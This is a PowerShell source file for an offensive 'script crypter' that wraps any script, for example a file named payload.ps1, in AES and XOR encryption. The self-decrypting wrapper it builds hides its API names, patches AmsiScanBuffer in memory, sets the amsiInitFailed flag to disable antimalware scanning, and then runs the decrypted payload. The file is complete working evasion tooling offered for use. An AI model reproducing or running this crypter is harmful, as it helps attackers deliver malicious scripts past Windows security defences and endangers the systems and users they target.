<#
.SYNOPSIS
    Script crypter — wraps any .ps1 in AES+XOR encryption with AMSI bypass.
.DESCRIPTION
    Reads an input PowerShell script, encrypts it with AES-256-CBC + an XOR
    layer, and outputs a self-decrypting wrapper with:
      - Integrated AMSI/ETW bypass (Invoke-Stealth inlined)
      - Random AES key and IV (embedded in wrapper)
      - Randomised variable names throughout
      - Runtime decryption + ScriptBlock execution
.PARAMETER InputFile
    Path to the .ps1 script to encrypt.
.PARAMETER OutputFile
    Path for the encrypted output script.
.PARAMETER XorKey
    Single-byte XOR key for the outer encoding layer (0-255). Default: random.
.EXAMPLE
    . .\New-Crypt.ps1
    New-Crypt -InputFile .\payload.ps1 -OutputFile .\payload_enc.ps1
#>

function New-Crypt {
    [CmdletBinding()]
    param(
        [Parameter(Mandatory)][string]$InputFile,
        [Parameter(Mandatory)][string]$OutputFile,
        [int]$XorKey = -1
    )

    if (-not (Test-Path $InputFile)) {
        Write-Error "Input file not found: $InputFile"
        return
    }

    $plaintext = Get-Content $InputFile -Raw

    # --- Generate random crypto material ---
    $aesKey = [byte[]]::new(32)  # AES-256
    $aesIV  = [byte[]]::new(16)
    $rng = [Security.Cryptography.RNGCryptoServiceProvider]::new()
    $rng.GetBytes($aesKey)
    $rng.GetBytes($aesIV)
    $rng.Dispose()

    if ($XorKey -lt 0) { $XorKey = Get-Random -Minimum 1 -Maximum 256 }

    # --- AES encrypt ---
    $aes = [Security.Cryptography.AesManaged]::new()
    $aes.Key = $aesKey
    $aes.IV  = $aesIV
    $aes.Mode    = [Security.Cryptography.CipherMode]::CBC
    $aes.Padding = [Security.Cryptography.PaddingMode]::PKCS7

    $enc = $aes.CreateEncryptor()
    $ms  = [IO.MemoryStream]::new()
    $cs  = [Security.Cryptography.CryptoStream]::new($ms, $enc, [Security.Cryptography.CryptoStreamMode]::Write)
    $sw  = [IO.StreamWriter]::new($cs)
    $sw.Write($plaintext)
    $sw.Flush()
    $cs.FlushFinalBlock()
    $encrypted = $ms.ToArray()
    $ms.Dispose(); $cs.Dispose(); $aes.Dispose()

    # --- XOR layer ---
    for ($i = 0; $i -lt $encrypted.Length; $i++) {
        $encrypted[$i] = $encrypted[$i] -bxor $XorKey
    }

    $b64Payload = [Convert]::ToBase64String($encrypted)
    $b64Key     = [Convert]::ToBase64String($aesKey)
    $b64IV      = [Convert]::ToBase64String($aesIV)

    # --- Random variable names ---
    function rv { -join ((65..90)+(97..122) | Get-Random -Count 8 | ForEach-Object { [char]$_ }) }
    $vPayload = rv; $vKey = rv; $vIV = rv; $vXor = rv
    $vAes = rv; $vEnc = rv; $vMs = rv; $vCs = rv; $vSr = rv
    $vPlain = rv; $vBytes = rv; $vI = rv
    $vNs = rv; $vCn = rv; $vSrc = rv; $vT = rv
    $vK32 = rv; $vGpa = rv; $vLl = rv; $vVp = rv
    $vLib = rv; $vAddr = rv; $vOld = rv; $vPatch = rv
    $vTn = rv; $vFn = rv; $vFlags = rv; $vRef = rv; $vField = rv

    # --- Build self-decrypting wrapper ---
    $wrapper = @"
# Self-decrypting payload — generated $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')
function d([byte[]]`$e){-join(`$e|ForEach-Object{[char](`$_-bxor 0x37)})}
`$$vNs=-join((65..90)+(97..122)|Get-Random -Count 10|ForEach-Object{[char]`$_})
`$$vCn=-join((65..90)+(97..122)|Get-Random -Count 10|ForEach-Object{[char]`$_})
`$$vK32=d @(0x5C,0x52,0x45,0x59,0x52,0x5B,0x04,0x05)
`$$vGpa=d @(0x70,0x52,0x43,0x67,0x45,0x58,0x54,0x76,0x53,0x53,0x45,0x52,0x44,0x44)
`$$vLl=d @(0x7B,0x58,0x56,0x53,0x7B,0x5E,0x55,0x45,0x56,0x45,0x4E)
`$$vVp=d @(0x61,0x5E,0x45,0x43,0x42,0x56,0x5B,0x67,0x45,0x58,0x43,0x52,0x54,0x43)
`$$vSrc=@"
using System;using System.Runtime.InteropServices;
namespace `$(`$$vNs){public class `$(`$$vCn){
[DllImport("`$(`$$vK32)")]public static extern IntPtr `$(`$$vGpa)(IntPtr m,string p);
[DllImport("`$(`$$vK32)")]public static extern IntPtr `$(`$$vLl)(string l);
[DllImport("`$(`$$vK32)")]public static extern bool `$(`$$vVp)(IntPtr a,UIntPtr s,uint n,out uint o);}}
"@
try{Add-Type `$$vSrc -EA 0}catch{}
`$$vT=[Type]"`$(`$$vNs).`$(`$$vCn)"
`$$vLib=`$$vT::`$$vLl.Invoke((d @(0x56,0x5A,0x44,0x5E,0x19,0x53,0x5B,0x5B)))
if(`$$vLib -and `$$vLib-ne[IntPtr]::Zero){
`$$vAddr=`$$vT::`$$vGpa.Invoke(`$$vLib,(d @(0x76,0x5A,0x44,0x5E,0x64,0x54,0x56,0x59,0x75,0x42,0x51,0x51,0x52,0x45)))
if(`$$vAddr -and `$$vAddr-ne[IntPtr]::Zero){
`$$vOld=[uint32]0;`$$vT::`$$vVp.Invoke(`$$vAddr,[UIntPtr]6,0x40,[ref]`$$vOld)|Out-Null
`$$vPatch=[byte[]](0xB8,0x57,0x00,0x07,0x80,0xC3)
[Runtime.InteropServices.Marshal]::Copy(`$$vPatch,0,`$$vAddr,`$$vPatch.Length)
`$$vT::`$$vVp.Invoke(`$$vAddr,[UIntPtr]6,`$$vOld,[ref]`$$vOld)|Out-Null}}
try{`$$vTn=d @(0x64,0x4E,0x44,0x43,0x52,0x5A,0x19,0x7A,0x56,0x59,0x56,0x50,0x52,0x5A,0x52,0x59,0x43,0x19,0x76,0x42,0x43,0x58,0x5A,0x56,0x43,0x5E,0x58,0x59,0x19,0x76,0x5A,0x44,0x5E,0x62,0x43,0x5E,0x5B,0x44)
`$$vFn=d @(0x56,0x5A,0x44,0x5E,0x7E,0x59,0x5E,0x43,0x71,0x56,0x5E,0x5B,0x52,0x53)
`$$vFlags=d @(0x79,0x58,0x59,0x67,0x42,0x55,0x5B,0x5E,0x54,0x1B,0x64,0x43,0x56,0x43,0x5E,0x54)
`$$vRef=[Ref].Assembly.GetType(`$$vTn);if(`$$vRef){`$$vField=`$$vRef.GetField(`$$vFn,`$$vFlags);if(`$$vField){`$$vField.SetValue(`$null,`$true)}}}catch{}
`$$vPayload='$b64Payload'
`$$vKey=[Convert]::FromBase64String('$b64Key')
`$$vIV=[Convert]::FromBase64String('$b64IV')
`$$vXor=$XorKey
`$$vBytes=[Convert]::FromBase64String(`$$vPayload)
for(`$$vI=0;`$$vI-lt`$$vBytes.Length;`$$vI++){`$$vBytes[`$$vI]=`$$vBytes[`$$vI]-bxor`$$vXor}
`$$vAes=[Security.Cryptography.AesManaged]::new()
`$$vAes.Key=`$$vKey;`$$vAes.IV=`$$vIV
`$$vAes.Mode=[Security.Cryptography.CipherMode]::CBC
`$$vAes.Padding=[Security.Cryptography.PaddingMode]::PKCS7
`$$vEnc=`$$vAes.CreateDecryptor()
`$$vMs=[IO.MemoryStream]::new(`$$vBytes)
`$$vCs=[Security.Cryptography.CryptoStream]::new(`$$vMs,`$$vEnc,[Security.Cryptography.CryptoStreamMode]::Read)
`$$vSr=[IO.StreamReader]::new(`$$vCs)
`$$vPlain=`$$vSr.ReadToEnd()
`$$vMs.Dispose();`$$vCs.Dispose();`$$vAes.Dispose()
&([ScriptBlock]::Create(`$$vPlain))
"@

    Set-Content -Path $OutputFile -Value $wrapper -Encoding UTF8
    $outSize = (Get-Item $OutputFile).Length
    Write-Host "[+] Encrypted payload written to $OutputFile ($outSize bytes)"
    Write-Host "    AES-256-CBC + XOR($XorKey) + AMSI bypass + random vars"
}
